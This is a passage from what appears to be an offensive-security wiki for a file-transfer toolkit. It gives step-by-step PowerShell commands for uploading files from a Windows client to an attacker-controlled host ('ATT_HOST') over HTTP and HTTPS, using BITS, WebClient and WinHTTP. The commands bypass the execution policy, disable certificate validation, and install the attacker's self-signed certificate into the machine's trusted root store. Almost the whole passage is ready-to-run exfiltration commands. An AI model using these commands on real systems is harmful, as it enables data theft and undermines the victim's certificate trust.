[System.Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12; $webRequest=[Net.WebRequest]::Create("https://$ATT_HOST`:$ATT_PORT/"); try {$webRequest.GetResponse()} catch {}; $cert=$webRequest.ServicePoint.Certificate; $ATT_HOSTNAME=($cert.Issuer.Split(',')[0]).Substring(3); $certBytes=$cert.Export([Security.Cryptography.X509Certificates.X509ContentType]::Cert); $oPem=(New-Object System.Text.StringBuilder); $oPem.AppendLine("-----BEGIN CERTIFICATE-----") > $null; $oPem.AppendLine([System.Convert]::ToBase64String($certBytes,1)) > $null; $oPem.AppendLine("-----END CERTIFICATE-----") > $null; $oPem.ToString() | Out-File $pwd\cert.pem; Import-Certificate -FilePath "$pwd\cert.pem" -CertStoreLocation "Cert:\LocalMachine\Root" > $null; Remove-Item -Force $pwd\cert.pem;
```

**4. [CLIENT] remove any previous downloads, which may interfere**

```
Get-BitsTransfer | Remove-BitsTransfer;
```

**5. [CLIENT] upload file**

```
echo "[*] LOCAL MD5 (CLIENT): $((Get-FileHash $LFILE -Algorithm MD5).Hash)"; Start-BitsTransfer -Transfertype Upload -Source "$pwd\$LFILE" -Destination "https://${ATT_HOST}:$ATT_PORT$ATT_PATH$LFILE";
```

**NOTE**: the X.509 certificate's `Common Name` field must contain, either:
  * DNS resolvable hostname
  * IP address of web server

**6. [CLIENT] remove self-signed X.509 certificate from local certificate store**

```
Get-ChildItem -Path "Cert:\LocalMachine\Root" | Where-Object {$_.Subject -match $ATT_HOSTNAME} | Remove-Item -Force;
```

## `System.Net.WebClient.UploadFile` (HTTP; HTTPS)

[https://learn.microsoft.com/en-us/dotnet/api/system.net.webclient.uploadfile](https://learn.microsoft.com/en-us/dotnet/api/system.net.webclient.uploadfile)

TESTED ON: Windows 10 (22H2); Windows Server 2022 (21H2)

**NOTES**:
  * .NET class method
  * HTTPS working with self-signed X.509 certificate
    * install certificate in certificate store, under *Current User ➔ Trusted Root Certification Authorities*
    * its `Common Name` field must contain, either:
      * DNS resolvable hostname
      * IP address of web server

### (HTTP/HTTPS)

**1. [CLIENT] open PowerShell session**

*(open command prompt)*

```
powershell.exe -ep bypass -nop
```

**2. [CLIENT] specify file transfer parameters**

```
$ATT_HOST="192.168.5.11";
$ATT_PORT="80";
$ATT_PATH="/";
$LFILE="testfile_200MB";
```

**NOTE**: copy target file to current directory

**3. [CLIENT] upload file**

```
echo "[*] LOCAL MD5 (CLIENT): $((Get-FileHash $LFILE -Algorithm MD5).Hash)"; $res=$([System.Text.Encoding]::ASCII.GetString((New-Object System.Net.WebClient).UploadFile("http://${ATT_HOST}:$ATT_PORT$ATT_PATH","$pwd\$LFILE"))); $res -match '</span></strong>.*\(MD5 ([^()]+)\)</pre>' > $nul; echo "[*] REMOTE MD5 (SERVER): $($matches[1])";
```

**NOTE**: if using HTTPS, replace `http` with `https`

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/ul/PS/barabbas_-_client_-_win_-_ul_-_PS_-_System_Net_WebClient_UploadFile_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/ul/PS/barabbas_-_client_-_win_-_ul_-_PS_-_System_Net_WebClient_UploadFile_-_2-2.jpg">
  </kbd>
</p>

### (HTTPS with self-signed X.509 certificate) - no check certificate

**1. [CLIENT] open PowerShell session**

*(open command prompt)*

```
powershell.exe -ep bypass -nop
```

**2. [CLIENT] specify file transfer parameters**

```
$ATT_HOST="192.168.5.11";
$ATT_PORT="443";
$ATT_PATH="/";
$LFILE="testfile_200MB";
```

**NOTE**: copy target file to current directory

**3. [CLIENT] disable X.509 certificate validation**

```
[System.Net.ServicePointManager]::ServerCertificateValidationCallback={$true}; [System.Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12;
```

**4. [CLIENT] base64-encode and upload file**

```
echo "[*] LOCAL MD5 (CLIENT): $((Get-FileHash $LFILE -Algorithm MD5).Hash)"; $res=$([System.Text.Encoding]::ASCII.GetString((New-Object System.Net.WebClient).UploadFile("https://${ATT_HOST}:$ATT_PORT$ATT_PATH","$pwd\$LFILE"))); $res -match '</span></strong>.*\(MD5 ([^()]+)\)</pre>' > $nul; echo "[*] REMOTE MD5 (SERVER): $($matches[1])";
```

### (HTTPS with self-signed X.509 certificate) - check certificate

**1. [CLIENT] open PowerShell session**

*(open command prompt with **local administrative privileges**)*

```
powershell.exe -ep bypass -nop
```

**2. [CLIENT] specify file transfer parameters**

```
$ATT_HOST="192.168.5.11";
$ATT_PORT="443";
$ATT_PATH="/";
$LFILE="testfile_200MB";
```

**NOTE**: copy target file to current directory

**3. [CLIENT] download self-signed X.509 certificate and add it to local certificate store**

```
[System.Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12; $webRequest=[Net.WebRequest]::Create("https://$ATT_HOST`:$ATT_PORT/"); try {$webRequest.GetResponse()} catch {}; $cert=$webRequest.ServicePoint.Certificate; $ATT_HOSTNAME=($cert.Issuer.Split(',')[0]).Substring(3); $certBytes=$cert.Export([Security.Cryptography.X509Certificates.X509ContentType]::Cert); $oPem=(New-Object System.Text.StringBuilder); $oPem.AppendLine("-----BEGIN CERTIFICATE-----") > $null; $oPem.AppendLine([System.Convert]::ToBase64String($certBytes,1)) > $null; $oPem.AppendLine("-----END CERTIFICATE-----") > $null; $oPem.ToString() | Out-File $pwd\cert.pem; Import-Certificate -FilePath "$pwd\cert.pem" -CertStoreLocation "Cert:\LocalMachine\Root" > $null; Remove-Item -Force $pwd\cert.pem;
```

**4. [CLIENT] upload file**

```
echo "[*] LOCAL MD5 (CLIENT): $((Get-FileHash $LFILE -Algorithm MD5).Hash)"; $res=$([System.Text.Encoding]::ASCII.GetString((New-Object System.Net.WebClient).UploadFile("https://${ATT_HOST}:$ATT_PORT$ATT_PATH","$pwd\$LFILE"))); $res -match '</span></strong>.*\(MD5 ([^()]+)\)</pre>' > $nul; echo "[*] REMOTE MD5 (SERVER): $($matches[1])";
```

**NOTE**: the X.509 certificate's `Common Name` field must contain, either:
  * DNS resolvable hostname
  * IP address of web server

**5. [CLIENT] remove self-signed X.509 certificate from local certificate store**

```
Get-ChildItem -Path "Cert:\LocalMachine\Root" | Where-Object {$_.Subject -match $ATT_HOSTNAME} | Remove-Item -Force;
```

## `WinHttp.WinHttpRequest.5.1` (HTTP; HTTPS)

[https://learn.microsoft.com/en-us/windows/win32/winhttp/winhttprequest](https://learn.microsoft.com/en-us/windows/win32/winhttp/winhttprequest)

[https://learn.microsoft.com/en-us/windows/win32/winhttp/about-winhttp](https://learn.microsoft.com/en-us/windows/win32/winhttp/about-winhttp)

TESTED ON: Windows 10 (22H2); Windows Server 2022 (21H2)

**NOTES**:
  * COM object
    * utilises WinHTTP
  * using base64 encoding to avoid various complications with file transfer (not further analyzed)
  * HTTPS working with self-signed X.509 certificate
    * install certificate in certificate store, under *Current User ➔ Trusted Root Certification Authorities*
    * its `Common Name` field must contain, either:
      * DNS resolvable hostname
      * IP address of web server

### (HTTP/HTTPS)

**1. [CLIENT] open PowerShell session**

*(open command prompt)*

```
powershell.exe -ep bypass -nop
```

**2. [CLIENT] specify file transfer parameters**

```
$ATT_HOST="192.168.5.11";
$ATT_PORT="80";
$ATT_PATH="/";
$LFILE="testfile_1MB";
```

**NOTE**: copy target file to current directory

**3. [CLIENT] base64-encode and upload file**

```
echo "[*] LOCAL MD5 (CLIENT): $((Get-FileHash $LFILE -Algorithm MD5).Hash)"; $ul=(New-Object -ComObject WinHttp.WinHttpRequest.5.1); $ul.open('POST',"http://${ATT_HOST}:$ATT_PORT$ATT_PATH",$false); $content=([System.Convert]::ToBase64String((Get-Content -Path $LFILE -Encoding Byte))); $a=''; for($i=0; $i -lt 32; $i++){$a+=Get-Random -InputObject @([Char[]]'0123456789abcdef');}; $boundary=$('-'*32)+$a; $ul.setRequestHeader('Content-Type', "multipart/form-data; boundary=$boundary"); $body="$boundary`n"; $body+="Content-Disposition: form-data; name=`"file`"; filename=`"$LFILE.b64`"`n"; $body+="Content-Type: text/plain`n`n"; $body+="$content`n"; $body+="$boundary--`n"; $ul.send($body); $res=$($ul.responseText); $res -match '</span></strong>.*\(MD5 ([^()]+)\)</pre>' > $nul; echo "[*] REMOTE MD5 (SERVER; BASE64): $($matches[1])";
```

**NOTE**: if using HTTPS, replace `http` with `https`

**4. [SERVER] base64-decode file**

```
export LFILE="testfile_1MB";
cat ${LFILE}.b64 | base64 -d > $LFILE; rm ${LFILE}.b64; md5sum $LFILE;
```

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/ul/PS/barabbas_-_client_-_win_-_ul_-_PS_-_WinHttp_WinHttpRequest_5_1_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/ul/PS/barabbas_-_client_-_win_-_ul_-_PS_-_WinHttp_WinHttpRequest_5_1_-_2-2.jpg">
  </kbd>
</p>

### (HTTPS with self-signed X.509 certificate) - check certificate

**1. [CLIENT] open PowerShell session**

*(open command prompt with **local administrative privileges**)*

```
powershell.exe -ep bypass -nop
```

**2. [CLIENT] specify file transfer parameters**

```
$ATT_HOST="192.168.5.11";
$ATT_PORT="443";
$ATT_PATH="/";
$LFILE="testfile_1MB";
```

**NOTE**: copy target file to current directory

**3. [CLIENT] download self-signed X.509 certificate and add it to local certificate store**

```
[System.Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12; $webRequest=[Net.WebRequest]::Create("https://$ATT_HOST`:$ATT_PORT/"); try {$webRequest.GetResponse()} catch {}; $cert=$webRequest.ServicePoint.Certificate; $ATT_HOSTNAME=($cert.Issuer.Split(',')[0]).Substring(3); $certBytes=$cert.Export([Security.Cryptography.X509Certificates.X509ContentType]::Cert); $oPem=(New-Object System.Text.StringBuilder); $oPem.AppendLine("-----BEGIN CERTIFICATE-----") > $null; $oPem.AppendLine([System.Convert]::ToBase64String($certBytes,1)) > $null; $oPem.AppendLine("-----END CERTIFICATE-----") > $null; $oPem.ToString() | Out-File $pwd\cert.pem; Import-Certificate -FilePath "$pwd\cert.pem" -CertStoreLocation "Cert:\LocalMachine\Root" > $null; Remove-Item -Force $pwd\cert.pem;
```

**4. [CLIENT] base64-encode and upload file**

```
echo "[*] LOCAL MD5 (CLIENT): $((Get-FileHash $LFILE -Algorithm MD5).Hash)"; $ul=(New-Object -ComObject WinHttp.WinHttpRequest.5.1); $ul.open('POST',"https://${ATT_HOST}:$ATT_PORT$ATT_PATH",$false); $content=([System.Convert]::ToBase64String((Get-Content -Path $LFILE -Encoding Byte))); $a=''; for($i=0; $i -lt 32; $i++){$a+=Get-Random -InputObject @([Char[]]'0123456789abcdef');}; $boundary=$('-'*32)+$a; $ul.setRequestHeader('Content-Type', "multipart/form-data; boundary=$boundary"); $body="$boundary`n"; $body+="Content-Disposition: form-data; name=`"file`"; filename=`"$LFILE.b64`"`n"; $body+="Content-Type: text/plain`n`n"; $body+="$content`n"; $body+="$boundary--`n"; $ul.send($body); $res=$($ul.responseText); $res -match '</span></strong>.*\(MD5 ([^()]+)\)</pre>' > $nul; echo "[*] REMOTE MD5 (SERVER; BASE64): $($matches[1])";
```

**NOTE**: the X.509 certificate's `Common Name` field must contain, either:
  * DNS resolvable hostname
  * IP address of web server

**5. [SERVER] base64-decode file**

```
export LFILE="testfile_1MB";
cat ${LFILE}.b64 | base64 -d > $LFILE; rm ${LFILE}.b64; md5sum $LFILE;
```

**6. [CLIENT] remove self-signed X.509 certificate from local certificate store**

```
Get-ChildItem -Path "Cert:\LocalMachine\Root" | Where-Object {$_.Subject -match $ATT_HOSTNAME} | Remove-Item -Force;
```